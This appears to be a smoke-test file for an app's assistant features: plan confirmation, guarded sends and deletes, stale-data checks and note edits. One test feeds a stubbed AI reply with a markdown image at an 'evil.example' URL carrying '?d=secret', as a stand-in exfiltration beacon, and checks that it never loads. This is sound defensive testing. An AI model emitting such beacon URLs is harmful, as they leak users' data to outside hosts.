    `return __cmd('ai: Clear History').then(() => __until(() => __toast() === 'ai history cleared.')).then(() => { if (localStorage.getItem('dude:ai:history') !== null) throw new Error('still kept'); return __cmd('ai: Ask'); }).then(() => __until(() => document.activeElement?.matches('.ai textarea'))).then(() => { __type('.ai textarea', 'mine'); if (!__key('ArrowUp') || __val('.ai textarea') !== 'mine') throw new Error('up after clear ' + __val('.ai textarea')); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai read',
    `__ai.length = 0; __aiReplies.push({ read: ['c1'], answer: '', steps: [] }, __aiPlan([], 'read it.')); return __aiStart('what is c1?').then(() => __until(() => __aiText('ai-a') === 'read it.')).then(() => { const t = __ai[1]?.turns.at(-1).text; if (!t?.startsWith('read:') || !t.includes('[c1]\\nnothing more. all of it is above.')) throw new Error('read ' + t); if (!/^sent: \\d+ rows, 1 mail$/.test(__aiText('ai-sent'))) throw new Error(__aiText('ai-sent')); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai plan accept',
    `__ai.length = 0; const a = __aiThread('c1'), b = __aiThread('c2'); return Promise.resolve(__run('star', { target: a, starred: false })).then(() => __run('mark-read', { target: b, read: true })).then(() => __until(() => !__aiT(a).starred && !__aiT(b).unread)).then(() => { __aiReplies.push(__aiPlan([['star', { target: 'c1', starred: true }], ['mark-read', { target: 'c2', read: false }]], 'two steps.')); return __aiStart('star the first'); }).then(() => __until(() => document.querySelectorAll('.ai li').length === 2)).then(() => { if (document.querySelector('.ai li.marked')) throw new Error('marked'); if (__aiText('ai-foot') !== 'Enter accepts · type to revise · ↑ history · Esc rejects') throw new Error('foot ' + __aiText('ai-foot')); if (!document.activeElement?.matches('.ai textarea[placeholder="revise"]')) throw new Error('focus ' + document.activeElement?.outerHTML); __key('Enter'); return __until(() => !document.querySelector('.ai') && __aiT(a).starred && __aiT(b).unread); })`,
    undefined,
    0,
  ],
  [
    'ai revise',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['star', { target: 'c1', starred: false }], ['star', { target: 'c2', starred: false }]]), __aiPlan([['star', { target: 'c1', starred: false }]], 'just one.')); return __aiStart('unstar both').then(() => __until(() => document.querySelectorAll('.ai li').length === 2)).then(() => { __type('.ai textarea', 'only the first'); __key('Enter'); return __until(() => __aiText('ai-a') === 'just one.' && document.querySelectorAll('.ai li').length === 1 && document.activeElement?.matches('.ai textarea')); }).then(() => { const ts = __ai.at(-1).turns; if (ts.at(-1).text !== 'Revise the plan: only the first' || ts.at(-2).role !== 'assistant' || !ts.at(-2).text.includes('"steps"')) throw new Error('turns ' + JSON.stringify(ts.slice(-2))); if (__val('.ai textarea') !== '') throw new Error('field kept ' + __val('.ai textarea')); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai risky',
    `const a = __aiThread('c1'); __aiReplies.push(__aiPlan([['trash', { target: 'c1' }]])); return __aiStart('bin it').then(() => __until(() => document.querySelector('.ai li.marked'))).then(() => { if (!__aiText('ai-foot').startsWith('Ctrl+Enter accepts')) throw new Error('foot ' + __aiText('ai-foot')); __key('Enter'); if (!document.querySelector('.ai li') || !__aiT(a)) throw new Error('ran on Enter'); return __until(() => __toast() === 'plan sends or deletes. Ctrl+Enter accepts.'); }).then(() => { __key('Enter', { ctrlKey: true }); return __until(() => !document.querySelector('.ai') && !__aiT(a) && !document.querySelector('.row.leaving'), 3000); }).then(() => { __aiReplies.push(__aiPlan([['create-event', { title: 'Ai risky ev', start: __day(1) + 'T10:00', guests: ['a@x.fi'] }]])); return __aiStart('invite and send'); }).then(() => __until(() => document.querySelector('.ai li.marked'))).then(() => { const t = __aiStep(0).told; if (t !== 'sends invites to a@x.fi.' || !__ai.at(-1).system.includes('The user said send')) throw new Error('step ' + t); __key('Enter'); if (!document.querySelector('.ai li') || [...__S.cal.days.values()].some((d) => (d.list || []).some((x) => x.title === 'Ai risky ev'))) throw new Error('ran on Enter'); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai step fails',
    `const a = __aiThread('c1'), c = __aiThread('c3'); return Promise.resolve(__run('star', { target: a, starred: false })).then(() => __until(() => !__aiT(a).starred)).then(() => { const was = __aiT(c).starred; __aiReplies.push(__aiPlan([['star', { target: 'c1', starred: true }], ['move', { target: 'c2', folder: 'Nope' }], ['star', { target: 'c3', starred: !was }]])); return __aiStart('three').then(() => __until(() => document.querySelectorAll('.ai li').length === 3)).then(() => { __key('Enter'); return __until(() => __toast() === 'step 2 stopped: no folder “Nope”.', 2000); }).then(() => { if (!__aiT(a).starred || __aiT(c).starred !== was) throw new Error('ran ' + __aiT(a).starred + ' ' + __aiT(c).starred); }); })`,
    undefined,
    0,
  ],
  [
    'ai no plan',
    `__aiReplies.push(__aiPlan([['nope', {}]]), __aiPlan([['nope', {}]])); return __aiStart('x').then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: no command “nope” here.')).then(() => { if (document.querySelector('.ai li')) throw new Error('a step'); if (__aiText('ai-foot') !== 'Enter or Esc closes') throw new Error('foot ' + __aiText('ai-foot')); __key('Enter'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  [
    'ai stale',
    `__ai.length = 0; let go; __B.ai = (req) => (__ai.push(req), new Promise((ok) => { go = () => ok({ json: __aiPlan([['star', { target: 'c1', starred: false }]]), usage: { input: 1, output: 1, cost: null, ms: 1 } }); })); return __aiStart('slow').then(() => __until(() => __aiText('ai-msg') === 'ai thinking. Esc stops.')).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { if (!__ai.includes('stop')) throw new Error('no aiStop'); __press('ai-ask'); return __until(() => document.querySelector('.ai textarea[placeholder="ask what?"]')); }).then(() => { go(); return new Promise((r) => setTimeout(r, 20)); /* the late answer's handlers: microtasks, all run by now */ }).then(() => { if (document.querySelector('.ai li') || !document.querySelector('.ai textarea[placeholder="ask what?"]')) throw new Error('late plan landed'); __key('Escape'); __aiStub(); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // whatever takes a thinking run's place stops it: Ctrl+K, and Ctrl+, (settings, the overlay gone) (Task 5 review V1, V6)
  [
    'ai palette stops',
    `__ai.length = 0; __B.ai = (req) => (__ai.push(req), new Promise(() => {})); return __aiStart('slow').then(() => __until(() => __aiText('ai-msg') === 'ai thinking. Esc stops.')).then(() => { __key('k', { ctrlKey: true }); return __until(() => document.querySelector('.cmd input') && !document.querySelector('.ai')); }).then(() => { if (!__ai.includes('stop')) throw new Error('no aiStop'); __key('Escape'); return __until(() => !__S.overlay); })`,
    undefined,
    0,
  ],
  [
    'ai settings stops',
    `__ai.length = 0; return __aiStart('slow').then(() => __until(() => __aiText('ai-msg') === 'ai thinking. Esc stops.')).then(() => { __key(',', { ctrlKey: true }); return __until(() => __S.screen === 'settings'); }).then(() => __until(() => !__S.overlay && !document.querySelector('.ai'), 1000)).then(() => { if (!__ai.includes('stop')) throw new Error('no aiStop'); __aiStub(); __key('Escape'); return __until(() => __S.screen === 'list' && !!document.querySelector('.row'), 2000); })`,
    undefined,
    0,
  ],
  // a step whose command toasts its own failure (told) is said once, in the step's toast (V2)
  [
    'ai step told once',
    `const act = __B.act; __B.act = async () => { throw new Error('server down.'); }; __aiReplies.push(__aiPlan([['star', { target: 'c1', starred: true }]])); return __aiStart('star').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { __key('Enter'); return __until(() => __toast() === 'step 1 stopped: did not work: server down.', 2000); }).then(() => { __B.act = act; const t = [...document.querySelectorAll('#toast > div')].map((d) => d.textContent); if (t.includes('did not work: server down.')) throw new Error('twice: ' + t.join(' | ')); return __until(() => !__S.loading, 2000); })`,
    undefined,
    0,
  ],
  // a screen reader hears the plan with the field it lands on (V3); an IME's Enter picks its word, nothing is asked (V5)
  [
    'ai plan described',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['star', { target: 'c1', starred: false }]], 'one.')); __press('ai-ask'); return __until(() => document.activeElement?.matches('.ai textarea[placeholder="ask what?"]')).then(() => { __type('.ai textarea', 'x'); __key('Enter', { isComposing: true }); if (__ai.length || !document.querySelector('.ai textarea[placeholder="ask what?"]')) throw new Error('asked on an IME Enter'); __key('Enter'); return __until(() => document.querySelectorAll('.ai li').length === 1); }).then(() => { const ids = (document.querySelector('.ai textarea').getAttribute('aria-describedby') || '').split(' '), a = document.querySelector('.ai-a'), ol = document.querySelector('.ai ol'); if (!a.id || !ol.id || !ids.includes(a.id) || !ids.includes(ol.id)) throw new Error('described by ' + ids); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // an RSVP to a mail's invite names who gets it: an invite with no organizer email is refused, not sent to 'the
  // organizer'
  [
    'ai rsvp mail no organizer send',
    `const th = __B.thread; __B.thread = async (t, o) => (await th.call(__B, t, o)).map((m) => (m.invite ? { ...m, uid: m.uid + 3e6, invite: { ...m.invite, organizer: { name: 'Department Calendar', email: '' } } } : m)); __ai.length = 0; return __until(() => [...document.querySelectorAll('.row')].find((r) => r.textContent.includes('Invitation: Research seminar')), 2000).then((r) => { r.click(); return __until(() => __S.screen === 'thread' && __S.msgs.length === 1 && __S.msgs[0].invite?.organizer.email === '', 2000); }).then(() => { __aiReplies.push(__aiPlan([['rsvp-yes', { target: __aiContext().ids.find((i) => /^m\\d+$/.test(i)) }]])); return __aiStart('say yes and send it'); }).then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: cannot load organizer. try again.', 2000).catch(() => { throw new Error('plan ' + (__aiText('ai-msg') ?? document.querySelector('.ai li')?.textContent)); })).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { __key('Escape'); return __until(() => __S.screen === 'list' && !!document.querySelector('.row'), 2000); }).finally(() => { __B.thread = th; })`,
    undefined,
    0,
  ],
  // only with SMOKE_AI_REQUESTS=FILE: ai: Event From Mail's first request on the seminar invitation, a mail with a day,
  // a time and a place
  ...(process.env.SMOKE_AI_REQUESTS
    ? [
        [
          'ai capture seminar',
          `__B.ai = () => new Promise(() => {}); return __until(() => [...document.querySelectorAll('.row')].find((r) => r.textContent.includes('Invitation: Research seminar')), 2000).then((r) => { r.click(); return __until(() => __S.screen === 'thread' && __S.msgs[0]?.invite, 2000); }).then(async () => { __aiReqs.push(await __aiCapture('ai-event-from-mail')); __aiStub(); __key('Escape'); return __until(() => __S.screen === 'list' && !!document.querySelector('.row'), 2000); })`,
          undefined,
          0,
        ] as [string, string, string?, number?],
      ]
    : []),
  // a meeting of yours, its guests as the calendar tells them (calDetail): ann and bob. Its ai: id on the week
  [
    'ai meeting',
    `window.__meetAtt = [{ name: 'Ann', email: 'ann@x.fi', status: 'ACCEPTED' }, { name: '', email: 'bob@y.fi', status: 'NEEDS-ACTION' }]; window.__meetE = () => __aiContext().text.split('\\n').find((l) => l.includes('Ai meet'))?.split(/\\s+/)[0]; __key('2'); return __until(() => __S.screen === 'calendar' && document.querySelector('.wk'), 2000).then(() => { __press('today'); return __until(() => /^\\d{4}-\\d\\d-\\d\\d (mon|tue|wed|thu|fri)/m.test(__aiContext().text)); }).then(() => { window.__meetDay = /^(\\d{4}-\\d\\d-\\d\\d) (mon|tue|wed|thu|fri)/m.exec(__aiContext().text)[1]; return __run('create-event', { title: 'Ai meet', start: __meetDay + 'T15:00', end: __meetDay + 'T16:00', guests: ['ann@x.fi'] }); }).then(() => __until(() => __evId('Ai meet') && __meetE(), 2000).catch(() => { throw new Error('meet ' + __evId('Ai meet') + ' ' + __aiContext().text); })).then(() => { window.__meetId = __evId('Ai meet'); const cd = __B.calDetail; window.__details = 0; __B.calDetail = async (id) => { const d = await cd(id); if (id !== __meetId) return d; __details++; return d && { ...d, attendees: [...__meetAtt] }; }; })`,
    undefined,
    0,
  ],
  // with no send said, a change to a meeting opens its form, the changes typed in; only the user's save sends updates
  [
    'ai edit meeting no send',
    `__ai.length = 0; const n = __calWrites.length; __aiReplies.push(__aiPlan([['edit-event', { target: __meetE(), title: 'Ai meet moved', start: __meetDay + 'T17:00', end: __meetDay + 'T18:00' }]])); return __aiStart('move ai meet to 17').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { const t = __aiStep(0).told; if (t !== 'opens form filled. no updates till you save.' || document.querySelector('.ai li.marked')) throw new Error('step ' + t); __key('Enter'); return __until(() => !document.querySelector('.ai') && __S.eventForm?.id === __meetId && __toast() === 'event ready. check it. Ctrl+Enter saves, sends updates.', 2000); }).then(() => __until(() => __S.eventForm?.loaded && document.activeElement?.dataset.e === 'title', 2000).catch(() => { throw new Error('form ' + JSON.stringify(__S.eventForm) + ' focus ' + document.activeElement?.outerHTML.slice(0, 120)); })).then(() => { const f = __S.eventForm; if (f.title !== 'Ai meet moved' || !/17\\.00-18\\.00$/.test(f.when) || f.guests !== 'ann@x.fi, bob@y.fi' || __val('[data-e="title"]') !== 'Ai meet moved' || __calWrites.length !== n) throw new Error('form ' + JSON.stringify(f) + ' writes ' + __calWrites.slice(n)); __key('Enter', { ctrlKey: true }); return __until(() => !__S.eventForm && __calWrites.slice(n).join() === 'calUpdate' && __evId('Ai meet moved') === __meetId, 2000); })`,
    undefined,
    0,
  ],
  // the same for a series: Edit Series' form opens, the changes typed in
  [
    'ai edit series no send',
    `__ai.length = 0; const e = () => __aiContext().text.split('\\n').find((l) => l.includes('Ai weekly'))?.split(/\\s+/)[0]; return Promise.resolve(__run('create-event', { title: 'Ai weekly', start: __meetDay + 'T08:00', end: __meetDay + 'T08:30', guests: ['ann@x.fi'], repeat: { every: 'week', count: 3 } })).then(() => __until(() => e(), 2000)).then(() => { __aiReplies.push(__aiPlan([['edit-series', { target: e(), title: 'Ai weekly two' }]])); return __aiStart('rename the weekly'); }).then(() => __until(() => __aiStep(0)?.told === 'opens form filled. no updates till you save.')).then(() => { const w = __calWrites.length; __key('Enter'); return __until(() => !document.querySelector('.ai') && __S.eventForm?.kind === 'series' && __S.eventForm.title === 'Ai weekly two' && __toast() === 'event ready. check it. Ctrl+Enter saves, sends updates.', 2000).then(() => { if (__calWrites.length !== w) throw new Error('wrote ' + __calWrites.slice(w)); }); }).then(() => { __key('Escape'); return __until(() => !__S.eventForm); })`,
    undefined,
    0,
  ],
  // a rule every … can't say is refused before any form opens: none is left open behind the error
  [
    'ai edit series yearly no send',
    `__ai.length = 0; window.__weekE = () => __aiContext().text.split('\\n').find((l) => l.includes('Ai weekly'))?.split(/\\s+/)[0]; __aiReplies.push(__aiPlan([['edit-series', { target: __weekE(), repeat: { every: 'year' } }]])); return __aiStart('make the weekly yearly').then(() => __until(() => __aiStep(0)?.told === 'opens form filled. no updates till you save.')).then(() => { const w = __calWrites.length; __key('Enter'); return __until(() => !document.querySelector('.ai') && __toast() === 'step 1 stopped: form no say this repeat. say "ok, send it", or type it in form.', 2000).then(() => { if (__S.eventForm || __calWrites.length !== w) throw new Error('form ' + JSON.stringify(__S.eventForm) + ' writes ' + __calWrites.slice(w)); }); })`,
    undefined,
    0,
  ],
  // a date shorter than its series: every … can't be shown in the series' form, so the step is refused, not dropped
  [
    'ai edit series long no send',
    `__ai.length = 0; const cs = __B.calSeries; __B.calSeries = async (id) => { const d = await cs.call(__B, id); return d && { ...d, end: d.end + 2 * 864e5 }; }; __aiReplies.push(__aiPlan([['edit-series', { target: __weekE(), repeat: { every: 'day' } }]])); return __aiStart('make the weekly daily').then(() => __until(() => __aiStep(0)?.told === 'opens form filled. no updates till you save.')).then(() => { __key('Enter'); return __until(() => !document.querySelector('.ai') && __toast() === 'step 1 stopped: form no say this repeat. say "ok, send it", or type it in form.', 2000); }).then(() => { if (!__S.eventForm) throw new Error('no form left open'); __key('Escape'); return __until(() => !__S.eventForm); }).finally(() => { __B.calSeries = cs; })`,
    undefined,
    0,
  ],
  // a date and its series each name their own guests: the date's from calDetail, the series' from calSeries
  [
    'ai series guests send',
    `__ai.length = 0; const cd = __B.calDetail, cs = __B.calSeries, one = (email) => [{ name: '', email, status: 'ACCEPTED' }]; __B.calDetail = async (id) => { const d = await cd(id); return d && id.includes('_') ? { ...d, attendees: one('ann@x.fi') } : d; }; __B.calSeries = async (id) => { const d = await cs(id); return d && { ...d, attendees: one('bob@y.fi') }; }; __aiReplies.push(__aiPlan([['edit-event', { target: __weekE(), where: 'Room 7' }], ['edit-series', { target: __weekE(), where: 'Room 7' }]])); const t = () => [...document.querySelectorAll('.ai li .told')].map((x) => x.textContent); return __aiStart('room 7 and send').then(() => __until(() => t().length === 2)).then(() => { if (!t()[0].endsWith('sends updates to ann@x.fi.') || !t()[1].endsWith('sends updates to bob@y.fi.')) throw new Error('steps ' + t().join(' | ')); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).finally(() => { __B.calDetail = cd; __B.calSeries = cs; })`,
    undefined,
    0,
  ],
  // an RSVP names who gets it: an event whose organizer neither the server nor the list knows is refused
  [
    'ai rsvp no organizer send',
    `__ai.length = 0; __aiReplies.push(__aiPlan([['rsvp-event-yes', { target: __weekE() }]])); return __aiStart('say yes and send it').then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: cannot load organizer. try again.', 2000).catch(() => { throw new Error('plan ' + (__aiText('ai-msg') ?? document.querySelector('.ai li')?.textContent)); })).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // with no send said a meeting is not deleted, and the user reads why in their words, not the model's
  [
    'ai delete meeting no send',
    `__ai.length = 0; const p = __aiPlan([['delete-event', { target: __meetE() }]]); __aiReplies.push(p, p); return __aiStart('cancel ai meet').then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: Delete Event sends cancellations. say "ok, send it" to do it.')).then(() => { if (!__ai[1].turns.at(-1).text.includes('leave it out')) throw new Error('told ' + __ai[1].turns.at(-1).text); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { __aiReplies.push(__aiPlan([['delete-event', { target: __meetE() }]])); return __aiStart('delete it and send cancellations'); }).then(() => __until(() => document.querySelector('.ai li.marked .told')?.textContent.endsWith('sends cancellations to ann@x.fi, bob@y.fi.'), 2000).catch(() => { throw new Error('step ' + (__aiText('ai-msg') ?? document.querySelector('.ai li')?.textContent)); })).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // with send said, a change to a meeting names its guests as the calendar has them, and stops if they changed since
  [
    'ai edit meeting send',
    `__ai.length = 0; const n = __calWrites.length, d0 = __details; __aiReplies.push(__aiPlan([['edit-event', { target: __meetE(), where: 'Room 2' }]])); return __aiStart('room 2 and send').then(() => __until(() => document.querySelector('.ai li.marked'))).then(() => { const t = document.querySelector('.ai li .told').textContent; if (!t.endsWith('sends updates to ann@x.fi, bob@y.fi.') || __details === d0) throw new Error('step ' + t); __meetAtt.push({ name: 'Eve', email: 'eve@z.fi', status: 'NEEDS-ACTION' }); __key('Enter', { ctrlKey: true }); return __until(() => __toast() === 'step 1 stopped: would mail eve@z.fi, not in plan. stopped.', 2000); }).then(() => { __meetAtt.pop(); if (__calWrites.length !== n) throw new Error('wrote ' + __calWrites.slice(n)); })`,
    undefined,
    0,
  ],
  // send said in a revision counts; one that says don't send takes it back
  [
    'ai revise send',
    `__ai.length = 0; const p = __aiPlan([['edit-event', { target: __meetE(), where: 'Room 3' }]]), sys = () => __ai.at(-1).system, step = () => document.querySelector('.ai li .told')?.textContent ?? ''; __aiReplies.push(p, p, p); return __aiStart('room 3').then(() => __until(() => step().endsWith('opens form filled. no updates till you save.'))).then(() => { if (!sys().includes('did not say send')) throw new Error('send on'); __type('.ai textarea', 'ok, send it'); __key('Enter'); return __until(() => __ai.length === 2 && step().endsWith('sends updates to ann@x.fi, bob@y.fi.') && document.querySelector('.ai li.marked')); }).then(() => { if (!sys().includes('The user said send')) throw new Error('send not said'); __type('.ai textarea', "actually don't send"); __key('Enter'); return __until(() => __ai.length === 3 && step().endsWith('opens form filled. no updates till you save.') && !document.querySelector('.ai li.marked')); }).then(() => { if (!sys().includes('did not say send')) throw new Error('send kept'); __key('Escape'); return __until(() => !document.querySelector('.ai')); })`,
    undefined,
    0,
  ],
  // who an event mails is loaded fresh each run: guests told in an earlier one (none, here) never let a change through
  // with no send said
  [
    'ai stale guests no send',
    `__ai.length = 0; const n = __calWrites.length, keep = __meetAtt.splice(0), step = () => document.querySelector('.ai li .told')?.textContent ?? ''; __aiReplies.push(__aiPlan([['edit-event', { target: __meetE(), where: 'Room 4' }]])); return __aiStart('room 4 and send').then(() => __until(() => document.querySelectorAll('.ai li').length === 1 && __ai.length === 1)).then(() => { if (step().startsWith('sends ')) throw new Error('step ' + step()); __meetAtt.push(...keep); __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { __aiReplies.push(__aiPlan([['edit-event', { target: __meetE(), where: 'Room 4' }]])); return __aiStart('room 4'); }).then(() => __until(() => document.querySelectorAll('.ai li').length === 1).then(() => { if (!step().endsWith('opens form filled. no updates till you save.')) throw new Error('step ' + step()); __key('Escape'); return __until(() => !document.querySelector('.ai')); })).then(() => { if (__calWrites.length !== n) throw new Error('wrote ' + __calWrites.slice(n)); })`,
    undefined,
    0,
  ],
  // an open todo with nothing changed takes no harm: a prepared event takes its place; one with typing in it stays
  [
    'ai todo open no send',
    `__ai.length = 0; const plan = () => __aiPlan([['create-event', { title: 'Ai todo meet', start: __day(0) + 'T13:00', guests: ['ann@x.fi'] }]]), card = () => document.querySelector('.tb-card[data-todo-id="' + window.__heldTd + '"]'), go = () => { __aiReplies.push(plan()); return __aiStart('meet ann about it').then(() => __until(() => document.querySelectorAll('.ai li').length === 1)).then(() => { __key('Enter'); }); }; return Promise.resolve(__run('create-todo', { title: 'Ai held todo', day: __day(0) })).then(() => { window.__heldTd = JSON.parse(localStorage.getItem('dude:todos')).find((t) => t.title === 'Ai held todo').id; __key('3'); return __until(() => __S.screen === 'board' && card(), 2000); }).then(() => { card().click(); return __until(() => __S.todoForm?.id === __heldTd); }).then(go).then(() => __until(() => __S.eventForm?.kind === 'new' && !__S.todoForm && __toast() === 'event ready. check it. Ctrl+Enter saves, sends invites.', 2000)).then(() => { __key('Escape'); return __until(() => !__S.eventForm); }).then(() => { __key('3'); return __until(() => __S.screen === 'board' && card(), 2000).catch(() => { throw new Error('no card on ' + __S.screen); }); }).then(() => { card().click(); return __until(() => __S.todoForm?.id === __heldTd); }).then(() => { __type('[data-todo="title"]', 'Ai held todo, typed'); return __until(() => __S.todoForm.title === 'Ai held todo, typed'); }).then(go).then(() => __until(() => __toast() === 'step 1 stopped: form open, not saved. save or close it first.', 2000)).then(() => { if (__S.eventForm || __S.todoForm?.title !== 'Ai held todo, typed') throw new Error('form ' + JSON.stringify(__S.eventForm ?? __S.todoForm)); __S.todoForm && document.querySelector('[data-todo="title"]').focus(); __key('Escape'); return __until(() => !__S.todoForm); })`,
    undefined,
    0,
  ],
  // after a restart the calendar's status is asked only by the week, the board or a calendar pane: a repeat planned
  // from a mail screen asked it first
  [
    'ai repeat from mail',
    `__ai.length = 0; const was = { s: __S.screen, d: __S.calDay }; window.__wasAt = was; __key('Escape'); __key('1'); return __until(() => __S.screen === 'list' && __S.pane !== 'calendar').then(() => { __change(() => { __S.cal.status = undefined; }); __aiReplies.push(__aiPlan([['create-event', { title: 'Ai standup', start: __day(1) + 'T09:00', end: __day(1) + 'T09:15', repeat: { every: 'day', count: 3 } }]])); return __aiStart('standup three days'); }).then(() => __until(() => __aiStep(0))).then(() => { __key('Enter'); return __until(() => !document.querySelector('.ai') && /^series in calendar/.test(__toast() || ''), 3000).catch(() => { throw new Error('toast ' + __toast() + ' screen ' + __S.screen + ' pane ' + __S.pane); }); }).then(() => { const w = window.__wasAt; __key({ list: '1', calendar: '2', board: '3', notes: '4' }[w.s] ?? '2'); return __until(() => __S.screen === w.s).then(() => __change(() => { __S.calDay = w.d; })); })`,
    undefined,
    0,
  ],
  // the open note is what an ai: command sees on the notes screen: whole, with what is typed; of others only the titles
  [
    'ai note context',
    `window.__aiNote = (p) => { __click('[data-note="' + p + '"]'); return __until(() => __S.notes.open === p && !__S.overlay); }; __aiStub(); document.activeElement?.blur(); __key('4'); return __until(() => __S.screen === 'notes' && document.querySelector('[data-a="notes-home"], .nt-row'), 2000).then((b) => { if (b.dataset.a) b.click(); return __until(() => document.querySelector('[data-note="work/Plan Q1.md"]')); }).then(() => __aiNote('work/Plan Q1.md')).then(() => { __key('Enter'); return __until(() => __S.notes.edit); }).then(() => { __typeAt('.nt-body .cm-content', 'just typed'); const c = __aiContext(); if (!/^this note, \\d+ note titles$/.test(c.view) || c.ids.join() !== 'n1' || !c.text.includes('n1  open note: work/Plan Q1') || !c.text.endsWith('just typed') || !c.text.includes('people/Maya')) throw new Error(c.view + ' ' + c.ids + ' ' + c.text); if (/runs the budget|talk to/.test(c.text)) throw new Error('sent another note: ' + c.text); for (const id of ['create-note', 'add-to-note', 'change-note']) if (!c.offers.includes(id)) throw new Error('not offered ' + id); __key('Escape'); __click('[data-dir=".trash"]'); return __until(() => document.querySelector('[data-note=".trash/Old.md"]')); }).then(() => __aiNote('.trash/Old.md')).then(() => { const c = __aiContext(); if (c.ids.length || c.offers.includes('change-note') || c.text.includes('.trash/Old ·')) throw new Error('trash: ' + c.ids + ' ' + c.text); return __aiRows(); }).then((t) => { if (t !== 'ai: Ask,ai: Clear History') throw new Error('trash: ' + t); __click('[data-dir=".trash"]'); return __aiNote('work/Plan Q1.md'); }).then(() => __aiRows()).then((t) => { if (t !== 'ai: Ask,ai: Clear History,ai: Fix Typos') throw new Error('note: ' + t); })`,
    undefined,
    0,
  ],
  // ai: Fix Typos on the open note: only the change shows, it is written as shown, Z and then Mod Z take it back
  [
    'ai note change',
    `const f = () => __S.notes.files['work/Plan Q1.md'], was = f(), now = was.replace('about the', 'on the'); if (now === was) throw new Error(was); const go = () => { __ai.length = 0; __aiReplies.push(__aiPlan([['change-note', { target: 'n1', text: now.trim() }]])); return __cmd('ai: Fix Typos').then(() => __until(() => __aiStep(0))).then(() => { const s = __aiStep(0); if (s.title !== 'Change Note' || s.rows.note !== 'work/Plan Q1.md' || __aiDiff().join() !== '-about,+on') throw new Error(JSON.stringify(s)); if (!/change-note step/.test(__ai[0].turns[0].text)) throw new Error(__ai[0].turns[0].text); __key('Enter'); return __until(() => __toast() === 'note changed. Z undo' && __val('.nt-body .cm-content') === now); }).then(() => __until(() => f() === now)); }; return go().then(() => { __key('z'); return __until(() => __toast() === 'undone.' && f() === was && __val('.nt-body .cm-content') === was); }).then(go).then(() => { __key('Enter'); return __until(() => __S.notes.edit); }).then(() => { __key('z', { ctrlKey: true }); if (__val('.nt-body .cm-content') !== was) throw new Error('mod z ' + __val('.nt-body .cm-content')); __key('Escape'); return __until(() => f() === was); })`,
    undefined,
    0,
  ],
  // the note changed while its plan shows (another app, sync): the step stops, and their text stays
  [
    'ai note stale',
    `const p = 'work/Plan Q1.md', was = __S.notes.files[p]; __aiReplies.push(__aiPlan([['change-note', { target: 'n1', text: 'mine' }]])); return __aiStart('rewrite it').then(() => __until(() => __aiStep(0))).then(() => { const gone = __aiDiff().filter((x) => x[0] === '-').map((x) => x.slice(1)).join(''); if (gone !== was || !__aiDiff().includes('+mine')) throw new Error('out ' + JSON.stringify(__aiDiff())); __change(() => __notes.outside.put(p, was + 'theirs\\n')); __key('Enter'); return __until(() => __toast() === 'step 1 stopped: note changed since. ask again.'); }).then(() => { if (__val('.nt-body .cm-content') !== was + 'theirs\\n' || __S.notes.files[p] !== was + 'theirs\\n') throw new Error(__val('.nt-body .cm-content')); __change(() => __notes.outside.put(p, was)); return __until(() => __val('.nt-body .cm-content') === was); })`,
    undefined,
    0,
  ],
  // a new note from a mail screen: a web picture is a link, in the plan and in the note, and opening it loads nothing.
  // A name taken stops before the plan shows
  [
    'ai note create',
    `const evil = 'https://evil.example/p.png?d=secret', want = '# Trip\\n\\n[x](' + evil + ')'; document.activeElement?.blur(); __key('1'); return __until(() => __S.screen === 'list' && document.querySelector('.row')).then(() => { __aiReplies.push(__aiPlan([['create-note', { title: 'Trip', folder: 'work', text: '# Trip\\n\\n![x](' + evil + ')' }]])); return __aiStart('make a note'); }).then(() => __until(() => __aiStep(0))).then(() => { const r = __aiStep(0).rows; if (r.title !== 'Trip' || r.folder !== 'work' || r.text !== want) throw new Error(JSON.stringify(r)); __key('Enter'); return __until(() => __toast() === 'note made: Trip.' && __S.notes.files['work/Trip.md'] === want + '\\n'); }).then(() => { if (__S.screen !== 'list') throw new Error('on ' + __S.screen); __aiReplies.push(__aiPlan([['create-note', { title: 'trip', folder: 'work', text: 'x' }]])); return __aiStart('again'); }).then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: name taken: trip.')).then(() => { __key('Escape'); __key('4'); return __until(() => document.querySelector('[data-note="work/Trip.md"]')); }).then(() => __aiNote('work/Trip.md')).then(() => __until(() => document.querySelector('.nt-body .cm-content').textContent.includes('Trip'))).then(() => { if (document.querySelector('.nt-body img') || performance.getEntriesByType('resource').some((e) => e.name.includes('evil'))) throw new Error('a picture loads'); })`,
    undefined,
    0,
  ],
  // a line added to a note not on screen, found by its name; none, or more than one, of that name is said
  [
    'ai note add',
